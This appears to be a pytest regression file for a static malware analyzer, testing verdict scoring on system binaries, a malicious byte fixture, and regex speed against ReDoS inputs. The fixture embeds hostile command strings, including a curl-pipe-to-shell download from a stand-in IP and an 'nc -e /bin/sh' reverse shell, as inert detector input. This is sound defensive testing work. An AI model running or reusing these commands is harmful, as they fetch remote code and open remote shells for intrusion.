"""Regression tests for verdict scoring and ReDoS hardening.

Run: python3 -m pytest sandbox/worker/tests/test_verdict.py -q
 or: PYTHONPATH=sandbox/worker python3 sandbox/worker/tests/test_verdict.py
"""
import sys
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

from garuda_static.analyzer import analyze_sample
from garuda_static import network_ioc

BENIGN = [
    "/usr/bin/python3.11", "/usr/bin/python3.12", "/usr/bin/ssh",
    "/bin/ls", "/bin/cat", "/bin/bash", "/bin/true", "/bin/echo", "/bin/date",
    "/usr/bin/find", "/usr/bin/grep", "/usr/bin/sed", "/usr/bin/awk",
    "/usr/bin/tar", "/usr/bin/gzip", "/usr/bin/less", "/usr/bin/which", "/usr/bin/env",
]

MALICIOUS = (
    b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 40 + (
        b"http://evil-c2.tk/gate.php?bot=1 44.44.44.44:31337 "
        b"/bin/bash -c 'curl -s http://45.9.9.9/p.sh | sh' "
        b"nc -e /bin/sh 45.9.9.9 4444 powershell -enc AAAA "
        b"beacon /checkin /submit persistence /etc/cron.d/x"
    )
)


def _verdict(path: str) -> dict:
    return analyze_sample(Path(path).read_bytes())["static_verdict"]


def test_benign_binaries_are_clean():
    checked = 0
    for path in BENIGN:
        if not Path(path).exists():
            continue
        checked += 1
        v = _verdict(path)
        assert v["label"] == "no-indicators", f"{path} -> {v['label']} (should be clean)"
        assert v["effective_score"] == 0, f"{path} score {v['effective_score']} != 0"
    assert checked >= 5, "not enough system binaries available to test"


def test_malicious_fixture_is_flagged():
    v = analyze_sample(MALICIOUS)["static_verdict"]
    assert v["label"] in ("suspicious", "malicious"), f"label={v['label']}"
    assert v["effective_score"] >= 40, f"score={v['effective_score']}"


def test_single_high_signal_requires_corroboration():
    verdict = analyze_sample(b"44.44.44.44:31337")["static_verdict"]
    assert verdict["label"] == "no-indicators"
    assert verdict["effective_score"] == 0


def test_informational_url_is_not_malicious():
    verdict = analyze_sample(b"https://www.gnu.org/licenses/gpl.html")["static_verdict"]
    assert verdict["label"] == "no-indicators"
    assert verdict["risk_score"] == 0


def test_full_network_scan_is_bounded():
    for pattern in (b"0.", b"a1.", b"a-b.", b"1234.", b"a" * 61 + b"."):
        data = (pattern * (1_000_000 // len(pattern) + 1))[:1_000_000]
        start = time.perf_counter()
        network_ioc.analyze(data)
        assert time.perf_counter() - start < 2.0, f"slow pattern {pattern!r}"


def test_domain_regex_is_linear_on_pathological_input():
    for n in (10_000, 50_000, 1_000_000):
        data = (b"0." * n)[:n]
        start = time.time()
        list(network_ioc._DOMAIN.finditer(data))
        elapsed = time.time() - start
        assert elapsed < 2.0, f"{n} bytes took {elapsed:.2f}s (ReDoS regression)"


def test_domain_regex_still_matches_real_domains():
    for sample, expected in [
        (b"connect to evil-c2.com:443", "evil-c2.com"),
        (b"http://malware.example.org/x", "malware.example.org"),
        (b"sub.deep.evil.co.id", "sub.deep.evil.co.id"),
    ]:
        found = [m.decode() for m in network_ioc._DOMAIN.findall(sample)]
        assert expected in found, f"{expected} not found in {found}"


def test_shell_cmd_does_not_match_c_ternaries():
    from garuda_static import strings
    out = strings.analyze(b"p->pred_func != NULL entry->pred_func == p->pred")["iocs"]
    assert out["shell_cmds"] == [], f"false positive: {out['shell_cmds']}"


if __name__ == "__main__":
    failures = 0
    for name, fn in sorted(globals().items()):
        if name.startswith("test_") and callable(fn):
            try:
                fn()
                print(f"PASS {name}")
            except AssertionError as exc:
                failures += 1
                print(f"FAIL {name}: {exc}")
    print(f"\n{'FAILED' if failures else 'OK'} ({failures} failures)")
    sys.exit(1 if failures else 0)
